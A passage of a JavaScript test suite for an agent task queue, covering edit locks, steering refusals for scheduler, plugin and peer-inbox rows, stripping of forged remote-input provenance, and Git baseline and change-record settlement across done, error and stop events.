  assert.deepEqual((await lock('b', 'one', false)).queueEditLocks, ['queued']);
  await lock('a', 'two', true);
  await lock('a', 'one', false);
  assert.deepEqual((await lock('a', 'one', false)).queueEditLocks, ['queued']);
  assert.deepEqual((await lock('a', 'two', false)).queueEditLocks, []);
});

test('a queued row another controller is editing cannot be steered', async () => {
  const h = createHarness();
  await enqueue(h, 'steer-editing', { clientId: 'running', text: 'running' });
  const session = h.maker.getSession('steer-editing');
  let steers = 0;
  session.steer = async () => { steers += 1; return { accepted: true }; };
  await h.queue.enqueue('steer-editing', { clientId: 'queued', text: 'queued follow-up' });
  await h.queue.setEditLock('steer-editing', 'queued', true);

  assert.equal(await h.queue.steer('steer-editing', { clientId: 'queued', text: 'queued follow-up' }, undefined,
    { removeFromQueue: true }), false);
  assert.equal(steers, 0);
  assert.deepEqual(h.queue.projection('steer-editing').pendingQueue.map(item => item.clientId), ['queued']);
  assert.deepEqual(h.queue.projection('steer-editing').queueEditLocks, ['queued']);
  await h.queue.dispose();
});

const trustedHandoff = fields => ({ validateTarget: async () => ({ ok: true }), taskActionDeliveryGuard: async () => {}, ...fields });

test('silent script dispatch hands the original archive policy to the last queued turn', { timeout: 30_000 }, async t => {
  const archived = Promise.withResolvers();
  const calls = [];
  const h = createHarness({ onQuietSilentTurnArchive(id, policy) {
    calls.push({ id, policy });
    archived.resolve();
  } });
  t.after(() => h.queue.dispose());
  const id = 'silent-script';
  const policy = { startedAtMs: 100, priorArchivedAt: 50, createdForSilentDispatch: false };
  const handoff = trustedHandoff({ silent: true, origin: { kind: 'scheduler', scheduleId: 'weekly', scheduleName: 'Weekly' } });
  await enqueueUntilSent(h, id, { clientId: 'first', text: 'first' }, 1, { ...handoff, quietArchiveOnSilentComplete: policy });
  await h.queue.enqueue(id, { clientId: 'second', text: 'second' }, handoff);
  const second = Promise.withResolvers();
  t.after(h.maker.onSent(sessionId => { if (sessionId === id) second.resolve(); }));
  h.maker.getSession(id).emit({ type: 'done', data: {} });
  await second.promise;
  assert.deepEqual(calls, []);
  h.maker.getSession(id).emit({ type: 'done', data: {} });
  await archived.promise;
  assert.deepEqual(calls, [{ id, policy }]);
});

test('the Host records each turn end inbox policy so a silent completion survives lost live activity', { timeout: 30_000 }, async t => {
  const recorded = [];
  let onRecorded = () => {};
  const nextRecord = () => new Promise(resolve => { onRecorded = resolve; });
  const h = createHarness({
    turnNotificationRegistry: createTurnNotificationRegistry(),
    recordTurnInboxPolicy: (id, policy) => { recorded.push([id, policy]); onRecorded(); },
  });
  t.after(() => h.queue.dispose());
  const id = 'silent-policy';
  await enqueueUntilSent(h, id, { clientId: 'silent-run', text: 'run' }, 1, trustedHandoff({ silent: true }));
  let recordedTurn = nextRecord();
  h.maker.getSession(id).emit({ type: 'done', data: {} });
  await recordedTurn;
  assert.deepEqual(recorded, [[id, 'silent']]);
  recorded.length = 0;
  await enqueueUntilSent(h, id, { clientId: 'loud-run', text: 'again' }, 2, trustedHandoff({}));
  recordedTurn = nextRecord();
  h.maker.getSession(id).emit({ type: 'done', data: {} });
  await recordedTurn;
  assert.deepEqual(recorded, [[id, undefined]]);
});

test('the Host records silence only on the trigger of a completed turn that was silenced', { timeout: 30_000 }, async t => {
  t = lifoCleanup(t);
  ensureUnitOwner();
  const db = unitDatabase.drizzle;
  const sessionOf = { ordinary: 'silent-triggers', failed: 'silent-trigger-failed', silenced: 'silent-triggers' };
  const letters = Object.keys(sessionOf);
  for (const id of new Set(Object.values(sessionOf))) {
    db.insert(sessions).values({ id, source: 'bot', workingDir: '/tmp', createdAt: 0, updatedAt: 0 }).run();
    t.after(() => { db.delete(messages).where(eq(messages.sessionId, id)).run(); db.delete(sessions).where(eq(sessions.id, id)).run(); });
  }
  db.insert(messages).values(letters.map((clientId, index) => ({ id: `row-${clientId}`, clientId, sessionId: sessionOf[clientId], role: 'user',
    content: JSON.stringify(clientId), agentMeta: JSON.stringify({ delivery: 'turn' }), createdAt: index }))).run();
  const metaOf = clientId => JSON.parse(db.select().from(messages).where(eq(messages.id, `row-${clientId}`)).get().agentMeta);
  let recorded = () => {};
  const h = createHarness({ turnNotificationRegistry: createTurnNotificationRegistry(), recordTurnInboxPolicy: () => recorded() });
  t.after(() => h.queue.dispose());
  const runTurn = async (clientId, count, silent, end) => {
    const id = sessionOf[clientId];
    await enqueueUntilSent(h, id, { clientId, text: clientId }, count, trustedHandoff(silent ? { silent } : {}));
    const settled = new Promise(resolve => { recorded = resolve; });
    h.maker.getSession(id).emit(end);
    await settled;
  };
  await runTurn('ordinary', 1, false, { type: 'done', data: {} });
  await runTurn('failed', 1, true, { type: 'error', data: { message: 'boom', isTerminal: true } });
  await runTurn('silenced', 2, true, { type: 'done', data: {} });
  await waitFor(() => metaOf('silenced').turnSilenced);
  assert.deepEqual(letters.map(clientId => [metaOf(clientId).delivery, metaOf(clientId).turnSilenced]),
    [['turn', undefined], ['turn', undefined], ['turn', true]]);
});

for (const [kind, handoff] of [
  ['scheduler', trustedHandoff({ origin: { kind: 'scheduler', scheduleId: 'schedule', scheduleName: 'Fixture', runId: 'run' } })],
  ['plugin', trustedHandoff({ sourcePlugin: { pluginId: 'plugin', name: 'Plugin' } })],
  ['silent', trustedHandoff({ origin: { kind: 'orca', senderSessionId: 'lead', senderLabel: 'Lead' }, silent: true })],
  ['Feishu card', trustedHandoff({ feishuCardReply: { cardId: 'card', inputDigest: 'digest' }, feishuGuestScope: 'mutating' })],
  ['Cindy message', trustedHandoff({ peerInbox: { messageId: 'message' } })],
]) {
  test(`a ${kind} row cannot be steered and stays queued`, async () => {
    const id = `steer-${kind}`;
    const h = createHarness();
    await enqueue(h, id, { clientId: 'running', text: 'running' });
    const session = h.maker.getSession(id);
    let steers = 0;
    session.steer = async () => { steers += 1; return { accepted: true }; };
    await h.queue.enqueue(id, { clientId: 'queued', text: 'queued follow-up' }, handoff);
    assert.deepEqual(h.queue.projection(id).pendingQueue.map(item => item.clientId), ['queued']);

    assert.equal(await h.queue.steer(id, { clientId: 'queued', text: 'queued follow-up' }, undefined,
      { removeFromQueue: true }), false);
    assert.equal(steers, 0);
    assert.deepEqual(h.queue.projection(id).pendingQueue.map(item => item.clientId), ['queued']);
    await h.queue.dispose();
  });
}

test('a Cindy message waits in the queue as a guest turn from its sender', async () => {
  const stored = { status: 'active', agentKind: 'claude-code', model: 'stored-model', workingDir: '/tmp', providerId: 'xd',
    permissionMode: 'ask', planModeEnabled: false };
  const h = createHarness({ readSession: async sessionId => sessionId === 'peer-gone' ? null
    : sessionId === 'peer-remote' ? { id: sessionId, ...stored, remoteHostId: 'ssh-host' } : { id: sessionId, ...stored } });
  const id = 'peer-task';
  const sourcePlugin = { pluginId: 'cindy-peer:00000000-0000-4000-8000-000000000002', name: 'Lin' };
  const handoff = { sourcePlugin, peerInbox: { messageId: 'message-1' }, firstInput: false };
  await enqueue(h, id, { clientId: 'running', text: 'running' });

  assert.deepEqual(await h.queue.enqueuePeerInbox(id, { clientId: 'peer-inbox:message-1', text: 'Is the build green?' }, handoff, () => {}), { ok: true });
  const queued = h.queue.orcaCoordinator().getQueueControlSnapshot(id).pendingQueue;
  assert.deepEqual(queued.map(item => [item.clientId, item.text, item.peerInbox, item.sourcePlugin]),
    [['peer-inbox:message-1', 'Is the build green?', { messageId: 'message-1' }, sourcePlugin]]);
  assert.equal(h.maker.getSession(id).sent.length, 1);
  assert.equal(await h.queue.hasPendingPeerInboxInput(id, 'message-1', 'peer-inbox:message-1', () => {}), true);
  assert.equal(await h.queue.hasPendingPeerInboxInput(id, 'message-1', 'older-claim', () => {}), false);
  const ownerChanged = () => { throw new Error('inbox owner changed'); };
  await assert.rejects(h.queue.hasPendingPeerInboxInput(id, 'message-1', 'peer-inbox:message-1', ownerChanged), /inbox owner changed/);

  assert.deepEqual(await h.queue.enqueuePeerInbox(id, { clientId: 'peer-inbox:message-1', text: 'Is the build green?' }, handoff, () => {}), { ok: true });
  assert.equal(h.queue.orcaCoordinator().getQueueControlSnapshot(id).pendingQueue.length, 1);

  for (const target of ['peer-gone', 'peer-remote']) {
    assert.deepEqual(await h.queue.enqueuePeerInbox(target, { clientId: 'peer-inbox:message-2', text: 'hello' }, handoff, () => {}),
      { ok: false, errorCode: 'NOT_FOUND' });
  }
  await h.queue.dispose();
});

test('a queued Orca row is steered only while its collaboration authority holds', async () => {
  let allowedChecks = Infinity;
  const authorityChecks = [];
  const h = createHarness({ getOrca: () => ({
    assertLocalExecution: async () => {},
    isHydrated: () => true,
    synthesize: async () => false,
    discardQueued() {},
    canRestoreReport: async () => false,
    noteUserMessageQueryable() {},
    dispatcher: {
      settleQueuedOrcaInterAgentAcceptedCallback: async () => {},
      rollbackQueuedOrcaInterAgentAcceptedCallback: async () => {},
      runQueuedOrcaInterAgentAcceptedCallback: async () => {},
      discardQueuedOrcaInterAgentAcceptedCallback() {},
    },
    async assertQueuedExecution(id, origin, item) {
      authorityChecks.push([id, origin.senderSessionId]);
      if (item.clientId === 'withdrawing') h.queue.orcaCoordinator().remove(id, item.clientId);
      if (authorityChecks.length > allowedChecks) throw new Error('Collaboration assignment is no longer active');
    },
  }) });
  const id = 'steer-orca';
  await enqueue(h, id, { clientId: 'running', text: 'running' });
  const session = h.maker.getSession(id);
  const steered = [];
  session.steer = async text => { steered.push(text); return { accepted: true }; };
  const orca = trustedHandoff({ origin: { kind: 'orca', senderSessionId: 'lead', senderLabel: 'Lead' } });
  for (const clientId of ['revoked', 'released', 'withdrawing', 'current']) {
    await h.queue.enqueue(id, { clientId, text: `${clientId} report` }, orca);
  }
  const steerRow = clientId => h.queue.steer(id, { clientId, text: `${clientId} report` }, undefined, { removeFromQueue: true });

  allowedChecks = 0;
  await assert.rejects(steerRow('revoked'), /no longer active/);
  allowedChecks = authorityChecks.length + 1;
  const releasedFrom = authorityChecks.length;
  await assert.rejects(steerRow('released'), /no longer active/);
  assert.equal(authorityChecks.length - releasedFrom, 2);
  assert.deepEqual(steered, []);
  assert.deepEqual(h.queue.projection(id).pendingQueue.map(item => item.clientId), ['revoked', 'released', 'withdrawing', 'current']);

  allowedChecks = Infinity;
  assert.equal(await steerRow('withdrawing'), false);
  assert.deepEqual(steered, []);
  assert.deepEqual(h.queue.projection(id).pendingQueue.map(item => item.clientId), ['revoked', 'released', 'current']);

  assert.equal(await steerRow('current'), true);
  await waitFor(() => steered.length === 1);
  assert.equal(steered[0].content, 'current report');
  assert.ok(authorityChecks.every(check => check[0] === id && check[1] === 'lead'));
  assert.deepEqual(h.queue.projection(id).pendingQueue.map(item => item.clientId), ['revoked', 'released']);
  await h.queue.dispose();
});

test('a queued-row steer from a stale clear boundary is refused and leaves the row queued', async () => {
  const h = createHarness();
  await enqueue(h, 'steer-stale', { clientId: 'running', text: 'running' });
  const session = h.maker.getSession('steer-stale');
  let steers = 0;
  session.steer = async () => { steers += 1; return { accepted: true }; };
  await h.queue.enqueue('steer-stale', { clientId: 'queued', text: 'queued follow-up' });

  await assert.rejects(h.queue.steer('steer-stale', { clientId: 'queued', text: 'queued follow-up' }, undefined,
    { removeFromQueue: true, expectedClearBoundaryMs: 12345 }));
  assert.equal(steers, 0);
  assert.deepEqual(h.queue.projection('steer-stale').pendingQueue.map(item => item.clientId), ['queued']);
  await h.queue.dispose();
});

test('shutdown drains other tasks before reporting a task teardown failure', async () => {
  let release, entered;
  const gate = new Promise(resolve => { release = resolve; });
  const started = new Promise(resolve => { entered = resolve; });
  const h = createHarness();
  await enqueue(h, 'failing', { clientId: 'a', text: 'run a' });
  await enqueue(h, 'draining', { clientId: 'b', text: 'run b' });
  h.maker.getSession('failing').abort = async () => { throw new Error('abort failed'); };
  h.maker.getSession('draining').abort = async () => { entered(); await gate; };
  let settled = false;
  const disposal = h.queue.dispose().then(() => { settled = true; return null; }, error => { settled = true; return error; });
  try {
    await started;
    await new Promise(resolve => setImmediate(resolve));
    assert.equal(settled, false, 'profile must stay leased while another task is stopping');
  } finally { release(); }
  const error = await disposal;
  assert.equal(error instanceof AggregateError, true);
  assert.match(error.errors[0].message, /abort failed/);
});

test('durable remote input retains authenticated provenance and strips forged privilege', async () => {
  const snapshots = [];
  const h = createHarness({ persistQueueSnapshot: async (_id, items) => snapshots.push(items) });
  await h.queue.setInteractionLock('remote-origin', 'hold', true);
  await runDeviceLinkInvokeContext({ controllerDeviceId: 'verified-phone', controllerPlatform: 'ios', channel: 'maker:input:enqueue' }, () =>
    h.queue.enqueue('remote-origin', { clientId: 'remote-one', text: 'from phone',
      sourceDevice: { deviceId: 'forged', platform: 'desktop' }, sourcePlugin: { id: 'forged' },
      bypassGhostHooks: true, origin: { kind: 'desktop' },
    }));
  const item = snapshots.at(-1)[0];
  assert.equal(item.fromDeviceLinkClient, true);
  assert.equal(item.fromMobileClient, true);
  assert.deepEqual(item.sourceDevice, { deviceId: 'verified-phone', platform: 'mobile' });
  assert.equal(item.bypassGhostHooks, undefined);
  assert.equal(item.sourcePlugin, undefined);
  assert.equal(item.origin, undefined);
  await h.queue.dispose();
});

test('a queued user turn opens its change record and Git baseline between the user row and dispatch, and closes both at done', async t => {
  t = lifoCleanup(t);
  const { configureUserDataDir } = await import('../../../desktop/src/main/userDataPath.ts');
  const { captureKnownFileBefore, waitForTurnChangeSetPersistence } = await import('../../../desktop/src/main/turn-change-set/store.ts');
  const { turnChangeSetSessionDirectory } = await import('../../../desktop/src/main/turn-change-set/storagePaths.ts');
  const profile = mkdtempSync(path.join(os.tmpdir(), 'cindy-host-turn-change-'));
  const workDir = mkdtempSync(path.join(os.tmpdir(), 'cindy-host-turn-work-'));
  t.after(() => { rmSync(profile, { recursive: true, force: true }); rmSync(workDir, { recursive: true, force: true }); });
  configureUserDataDir(profile);
  writeFileSync(path.join(workDir, 'a.txt'), 'one\n');
  const calls = [];
  let h;
  const gitSnapshot = {
    async onTurnStart(id) {
      calls.push(['start', id, h.persisted.filter(row => row.role === 'user').length, h.maker.getSession(id)?.sent.length ?? 0]);
    },
    onTurnAbort(id) { calls.push(['abort', id]); },
    async onTurnEnd(id) { calls.push(['end', id]); },
    onSessionClosed() {},
  };
  h = createHarness({ getGitSnapshot: () => gitSnapshot,
    readSession: async id => ({ id, status: 'active', agentKind: 'claude-code', model: 'stored-model',
      workingDir: workDir, providerId: 'xd', permissionMode: 'ask', planModeEnabled: false }) });
  await enqueue(h, 'task-change', { clientId: 'u-change', text: 'edit a.txt' });
  assert.deepEqual(calls, [['start', 'task-change', 1, 0]]);

  await captureKnownFileBefore({ sessionId: 'task-change', provider: 'claude-code', cwd: workDir,
    targetPath: path.join(workDir, 'a.txt') });
  writeFileSync(path.join(workDir, 'a.txt'), 'two\n');
  h.maker.getSession('task-change').emit({ type: 'done', data: {} });
  await waitFor(() => calls.some(call => call[0] === 'end'));
  await waitForTurnChangeSetPersistence();
  const index = JSON.parse(readFileSync(path.join(turnChangeSetSessionDirectory(profile, 'task-change'), 'index.json'), 'utf8'));
  assert.deepEqual(index.entries.map(entry => entry.anchorClientId), ['u-change']);
  assert.deepEqual(calls.map(call => call[0]), ['start', 'end']);
  await h.queue.dispose();
});

test('a turn diff stays with the change record: it is not sent to clients or saved as history, as on the desktop', async t => {
  t = lifoCleanup(t);
  const h = createHarness();
  await enqueue(h, 'task-diff', { clientId: 'u-diff', text: 'edit' });
  const session = h.maker.getSession('task-diff');
  const rowsBefore = h.persisted.length;
  session.emit({ type: 'turn_diff', source: 'codex', data: { diff: 'diff --git a/a.txt b/a.txt\n' } });
  session.emit({ type: 'text', data: { text: 'edited', isFinal: true } });
  session.emit({ type: 'done', data: {} });
  await waitFor(() => !h.queue.projection('task-diff').turnInProgress);
  const published = h.events.filter(event => event.sessionId === 'task-diff').map(event => event.type);
  assert.equal(published.includes('turn_diff'), false);
  assert.ok(published.includes('text'), 'the events around it are still delivered');
  assert.deepEqual(h.persisted.slice(rowsBefore).map(row => row.role), ['assistant']);
  await h.queue.dispose();
});

const gitSettlementFixture = async (t, id) => {
  const f = await changeRecordFixture(t);
  const h = createHarness({ getGitSnapshot: () => f.gitSnapshot, readSession: f.readSession });
  await enqueue(h, id, { clientId: `${id}-1`, text: 'first' });
  const session = h.maker.getSession(id);
  const terminal = (type, generation = session.generation) => (type === 'done'
    ? { type: 'done', data: {}, sessionTurnGeneration: generation }
    : { type: 'error', data: { message: 'provider failed', isTerminal: true }, sessionTurnGeneration: generation });
  const settled = async () => { await waitFor(() => !h.queue.projection(id).turnInProgress); await new Promise(resolve => setImmediate(resolve)); };
  return { f, h, session, terminal, settled, git: () => f.calls.filter(call => call[0] !== 'closed').map(call => call[0]) };
};

test('a failed turn cancels its baseline once; an error followed by its done also takes the after-edit step, as on the desktop', async t => {
  t = lifoCleanup(t);
  const a = await gitSettlementFixture(t, 'git-error-done');
  a.session.emit(a.terminal('error'));
  a.session.emit(a.terminal('done'));
  a.session.emit(a.terminal('error'));
  a.session.emit(a.terminal('done'));
  await a.settled();
  assert.deepEqual(a.git(), ['start', 'abort', 'end']);
  await a.h.queue.dispose().catch(() => {});
  const b = await gitSettlementFixture(t, 'git-error-only');
  b.session.emit(b.terminal('error'));
  await b.settled();
  assert.deepEqual(b.git(), ['start', 'abort']);
  await b.h.queue.dispose().catch(() => {});
});

test('a stopped turn takes one after-edit step whether its done comes before or after the Host settles the stop', async t => {
  t = lifoCleanup(t);
  const a = await gitSettlementFixture(t, 'git-stop-done-first');
  a.session.abort = async () => { a.session.aborted += 1; a.session.emit(a.terminal('done')); };
  await a.h.queue.stop('git-stop-done-first');
  await a.settled();
  assert.deepEqual(a.git(), ['start', 'end']);
  await a.h.queue.dispose().catch(() => {});
  const b = await gitSettlementFixture(t, 'git-stop-host-first');
  await b.h.queue.stop('git-stop-host-first');
  await b.settled();
  assert.deepEqual(b.git(), ['start', 'end']);
  b.session.emit(b.terminal('error'));
  b.session.emit(b.terminal('done'));
  b.session.emit(b.terminal('done'));
  await new Promise(resolve => setImmediate(resolve));
  assert.deepEqual(b.git(), ['start', 'end']);
  await b.h.queue.dispose().catch(() => {});
});

for (const sequence of GIT_SETTLEMENT_SEQUENCES) {
  test(`the Git baseline of ${sequence.name} is settled as the shared table says`, async t => {
    t = lifoCleanup(t);
    const id = `git-sequence-${GIT_SETTLEMENT_SEQUENCES.indexOf(sequence)}`;
    const a = await gitSettlementFixture(t, id);
    for (const step of sequence.steps) {
      if (step === 'stop') await a.h.queue.stop(id);
      else if (step === 'stop-with-done') {
        a.session.abort = async () => { a.session.aborted += 1; a.session.emit(a.terminal('done')); };
        await a.h.queue.stop(id);
      } else if (step === 'continuation-done') a.session.emit({ ...a.terminal('done'), turnContinuationId: 0 });
      else a.session.emit(a.terminal(step));
    }
    await a.settled();
    assert.deepEqual(a.git().slice(1), sequence.host);
    assert.equal(sequence.difference === undefined, JSON.stringify(sequence.host) === JSON.stringify(sequence.desktop));
    await a.h.queue.dispose().catch(() => {});
  });
}

test('terminals of a stopped turn that arrive once the next turn has started leave the next baseline alone', async t => {
  t = lifoCleanup(t);
  const a = await gitSettlementFixture(t, 'git-stop-next');
  const stopped = a.session.generation;
  await a.h.queue.stop('git-stop-next');
  await a.settled();
  const start = a.f.gitSnapshot.onTurnStart;
  a.f.gitSnapshot.onTurnStart = async id => {
    await start(id);
    a.session.emit(a.terminal('done', stopped));
    a.session.emit(a.terminal('error', stopped));
  };
  await a.h.queue.enqueue('git-stop-next', { clientId: 'git-stop-next-2', text: 'second' });
  await waitFor(() => a.session.sent.length === 2);
  a.session.emit(a.terminal('done', stopped));
  a.session.emit(a.terminal('error', stopped));
  await new Promise(resolve => setImmediate(resolve));
  assert.deepEqual(a.git(), ['start', 'end', 'start']);
  assert.equal(a.h.queue.projection('git-stop-next').turnInProgress, true, 'the next turn is still running');
  a.session.emit(a.terminal('done'));
  await a.settled();
  assert.deepEqual(a.git(), ['start', 'end', 'start', 'end']);
  await a.h.queue.dispose().catch(() => {});
});

test('a failed turn in one task leaves the next turn of another task in the same repository its savepoint', { timeout: 120_000 }, async t => {
  t = lifoCleanup(t);
  const { execFileSync } = await import('node:child_process');
  const { realpathSync } = await import('node:fs');
  const { createHostGitSnapshot } = await import('./git-snapshot.ts');
  const { configureHostOwner } = await import('./claude-auth.mjs');
  const { listShadowSavepoints } = await import('../../../desktop/src/main/git-snapshot/gitSnapshotService.ts');
  const git = (...args) => execFileSync('git', args, { cwd: repo, encoding: 'utf8', env: { ...process.env, GIT_AUTHOR_NAME: 'Fixture',
    GIT_AUTHOR_EMAIL: 'fixture@example.invalid', GIT_COMMITTER_NAME: 'Fixture', GIT_COMMITTER_EMAIL: 'fixture@example.invalid' } });
  const profile = mkdtempSync(path.join(os.tmpdir(), 'cindy-host-concurrent-profile-'));
  const repo = realpathSync(mkdtempSync(path.join(os.tmpdir(), 'cindy-host-concurrent-repo-')));
  t.after(() => { rmSync(profile, { recursive: true, force: true }); rmSync(repo, { recursive: true, force: true }); });
  configureHostOwner({ userDataDir: profile, ownerId: 'concurrent-git-owner' });
  t.after(() => configureHostOwner({ userDataDir: profile, ownerId: null }));
  git('init', '-q', '-b', 'main');
  writeFileSync(path.join(repo, 'a.txt'), 'one\n');
  git('add', 'a.txt');
  git('commit', '-q', '-m', 'init');
  const snapshot = createHostGitSnapshot({ getSessionMeta: async () => ({ workDir: repo, agentKind: 'claude-code' }) },
    { getLatestUserMessage: async () => ({ clientId: 'user-1' }) });
  const dispatched = new Map(['repo-task-a', 'repo-task-b'].map(id => [id, Promise.withResolvers()]));
  const snapshotEnded = Promise.withResolvers();
  const onTurnEnd = snapshot.onTurnEnd.bind(snapshot);
  snapshot.onTurnEnd = (...args) => {
    const completion = onTurnEnd(...args);
    completion.then(snapshotEnded.resolve, snapshotEnded.reject);
    return completion;
  };
  const h = createHarness({ getGitSnapshot: () => snapshot,
    sent: id => dispatched.get(id)?.resolve(),
    readSession: async id => ({ id, status: 'active', agentKind: 'claude-code', model: 'stored-model',
      workingDir: repo, providerId: 'xd', permissionMode: 'ask', planModeEnabled: false }) });
  t.after(() => h.queue.dispose().catch(() => {}));
  await h.queue.enqueue('repo-task-a', { clientId: 'a-1', text: 'first' });
  await dispatched.get('repo-task-a').promise;
  const a = h.maker.getSession('repo-task-a');
  a.emit({ type: 'error', data: { message: 'provider failed', isTerminal: true }, sessionTurnGeneration: a.generation });
  await waitFor(() => !h.queue.projection('repo-task-a').turnInProgress);
  await h.queue.enqueue('repo-task-b', { clientId: 'b-1', text: 'second' });
  await dispatched.get('repo-task-b').promise;
  writeFileSync(path.join(repo, 'a.txt'), 'two\n');
  const b = h.maker.getSession('repo-task-b');
  b.emit({ type: 'done', data: {}, sessionTurnGeneration: b.generation });
  const pending = pendingTurnEndSnapshot(b, b.generation);
  assert.ok(pending);
  assert.equal(pendingTurnEndSnapshot(b, b.generation + 1), undefined);
  assert.equal(pendingTurnEndSnapshot(a, a.generation), undefined);
  await pending;
  await snapshotEnded.promise;
  assert.equal(pendingTurnEndSnapshot(b, b.generation), undefined);
  const labels = (await listShadowSavepoints(repo, 'repo-task-b')).entries.map(entry => entry.label);
  assert.deepEqual(labels, ['改动 a.txt', '本轮开始时的工作区基线']);
});

async function changeRecordFixture(t) {
  ensureUnitOwner();
  const { configureUserDataDir } = await import('../../../desktop/src/main/userDataPath.ts');
  const store = await import('../../../desktop/src/main/turn-change-set/store.ts');
  const { turnChangeSetSessionDirectory } = await import('../../../desktop/src/main/turn-change-set/storagePaths.ts');
  const profile = mkdtempSync(path.join(os.tmpdir(), 'cindy-host-turn-change-'));
  const workDir = mkdtempSync(path.join(os.tmpdir(), 'cindy-host-turn-work-'));
  t.after(() => { rmSync(profile, { recursive: true, force: true }); rmSync(workDir, { recursive: true, force: true }); });
  configureUserDataDir(profile);
  writeFileSync(path.join(workDir, 'a.txt'), 'one\n');
  const calls = [];
  const gitSnapshot = {
    async onTurnStart(id) { calls.push(['start', id]); },
    onTurnAbort(id) { calls.push(['abort', id]); },
    async onTurnEnd(id) { calls.push(['end', id]); },
    onSessionClosed(id) { calls.push(['closed', id]); },
  };
  const readSession = async id => ({ id, status: 'active', agentKind: 'claude-code', model: 'stored-model',
    workingDir: workDir, providerId: 'xd', permissionMode: 'ask', planModeEnabled: false });
  const capture = id => store.captureKnownFileBefore({ sessionId: id, provider: 'claude-code', cwd: workDir,
    targetPath: path.join(workDir, 'a.txt') });
  const entries = async id => {
    await store.waitForTurnChangeSetPersistence();
    const file = path.join(turnChangeSetSessionDirectory(profile, id), 'index.json');
    return existsSync(file) ? JSON.parse(readFileSync(file, 'utf8')).entries : [];
  };
  return { calls, gitSnapshot, readSession, capture, entries, workDir, store, profile };
}

test('FB-1022 a lost Host terminal seals the original change record while the queue head is edited', async t => {
  t = lifoCleanup(t);
  const f = await changeRecordFixture(t);
  const h = createHarness({ getGitSnapshot: () => f.gitSnapshot, readSession: f.readSession });
  t.after(() => h.queue.dispose());
  const id = 'lost-host-terminal-change-record';
  await enqueue(h, id, { clientId: 'original-edit', text: 'edit a.txt' });
  const session = h.maker.getSession(id);
  await f.capture(id);
  writeFileSync(path.join(f.workDir, 'a.txt'), 'two\n');
  await h.queue.enqueue(id, { clientId: 'head', text: 'head' });
  await h.queue.enqueue(id, { clientId: 'tail', text: 'tail' });
  await h.queue.setEditLock(id, 'head', true);
  const generation = session.getTurnGeneration();
  session.getObservedCurrentTurnTerminal = () => ({ kind: 'done', generation });
  session.running = false;
  const adapter = createQueueReorderAdapter({ getLiveSession: h.maker.getSession,
    hasSendToSessionLock: id => sendToSessionLocks.get(id) ?? false, getCoordinator: h.queue.orcaCoordinator });
  assert.deepEqual(await adapter.steerStoredControlMessage(id, 'tail'), { kind: 'queued', reason: 'NO_ACTIVE_TURN' });
  await waitFor(() => !h.queue.isTurnRunning(id));
  const entries = await f.entries(id);
  assert.deepEqual(entries.map(entry => [entry.anchorClientId, entry.state]), [['original-edit', 'partial']]);
  assert.deepEqual(session.sent, ['edit a.txt']);
  assert.deepEqual(h.queue.projection(id).pendingQueue.map(item => item.clientId), ['head', 'tail']);
  assert.deepEqual(h.queue.projection(id).queueEditLocks, ['head']);
  session.emit({ type: 'done', source: 'claude-code', data: { raw: { id: 'old-turn', status: 'completed' } },
    sessionInstanceId: session.instanceId, sessionTurnGeneration: generation });
  await settle();
  assert.deepEqual(await f.entries(id), entries);
  assert.deepEqual(f.calls, [['start', id], ['end', id]]);
  assert.deepEqual(session.sent, ['edit a.txt']);
  assert.deepEqual(h.queue.projection(id).pendingQueue.map(item => item.clientId), ['head', 'tail']);
});

for (const [label, terminal, state] of [
  ['a completed native turn', { type: 'done', data: { raw: { id: 'turn-1', status: 'completed' } } }, 'complete'],
  ['a native turn that did not complete', { type: 'done', data: { raw: { id: 'turn-2', status: 'interrupted' } } }, 'partial'],
  ['a terminal error', { type: 'error', data: { message: 'provider failed', isTerminal: true } }, 'partial'],
  ['a silent-stop done that does not continue', { type: 'done', data: { silentStop: true } }, 'complete'],
]) {
  test(`the change record of ${label} is stored as ${state}`, async t => {
    t = lifoCleanup(t);
    const f = await changeRecordFixture(t);
    const h = createHarness({ getGitSnapshot: () => f.gitSnapshot, readSession: f.readSession });
    const id = `task-${state}-${label.length}`;
    await enqueue(h, id, { clientId: `u-${label.length}`, text: 'edit a.txt' });
    await f.capture(id);
    writeFileSync(path.join(f.workDir, 'a.txt'), 'two\n');
    const silentStop = terminal.data?.silentStop === true;
    if (silentStop) {
      writeFileSync(path.join(f.profile, SILENT_STOP_AUTO_RESUME_SETTINGS_FILE), JSON.stringify({ enabled: false }));
      t.mock.timers.enable({ apis: ['setTimeout'] });
    }
    h.maker.getSession(id).emit(terminal);
    if (silentStop) {
      t.mock.timers.tick(SILENT_STOP_DECISION_DELAY_MS);
      await settleUntil(() => !h.queue.projection(id).turnInProgress, 'the silent stop settled');
      t.mock.timers.reset();
    } else {
      await waitFor(() => !h.queue.projection(id).turnInProgress);
    }
    assert.deepEqual((await f.entries(id)).map(entry => [entry.anchorClientId, entry.state]), [[`u-${label.length}`, state]]);
    await h.queue.dispose().catch(() => {});
  });
}

test('a durable user turn that is not dispatched drops its change record and Git baseline', async t => {
  t = lifoCleanup(t);
  const f = await changeRecordFixture(t);
  const h = createHarness({ getGitSnapshot: () => f.gitSnapshot, readSession: f.readSession });
  const create = h.maker.createSession;
  h.maker.createSession = async opts => {
    const session = await create(opts);
    session.send = async (_text, sendOpts = {}) => {
      sendOpts.onTurnReserved?.(++session.generation);
      await sendOpts.beforeProviderStart?.();
      await sendOpts.onAccepted?.(sendOpts.signal);
      await f.capture(opts.id);
      writeFileSync(path.join(f.workDir, 'a.txt'), 'refused edit\n');
      return { accepted: false };
    };
    return session;
  };
  await h.queue.enqueue('s-undispatched', { clientId: 'never-dispatched', text: 'refused' });
  await waitFor(() => f.calls.some(call => call[0] === 'abort'));
  assert.deepEqual(f.calls, [['start', 's-undispatched'], ['abort', 's-undispatched']]);
  await f.store.finalizeTurnChangeSet('s-undispatched', null, 'complete');
  assert.deepEqual(await f.entries('s-undispatched'), []);
  await h.queue.dispose();
});

test('close cleanup follows the bound instance, not the task id', async t => {
  t = lifoCleanup(t);
  const f = await changeRecordFixture(t);
  const h = createHarness({ getGitSnapshot: () => f.gitSnapshot, readSession: f.readSession });
  const create = h.maker.createSession;
  const statusListeners = new Map();
  h.maker.createSession = async opts => {
    const session = await create(opts);
    const listeners = new Set();
    session.onStatusChange = listener => { listeners.add(listener); return () => listeners.delete(listener); };
    statusListeners.set(session, listeners);
    return session;
  };
  const closeInstance = session => { for (const listener of [...statusListeners.get(session)]) listener('closed'); };

  await enqueue(h, 'task-swap', { clientId: 'u-first', text: 'first' });
  const first = h.maker.getSession('task-swap');
  first.emit({ type: 'done', data: {} });
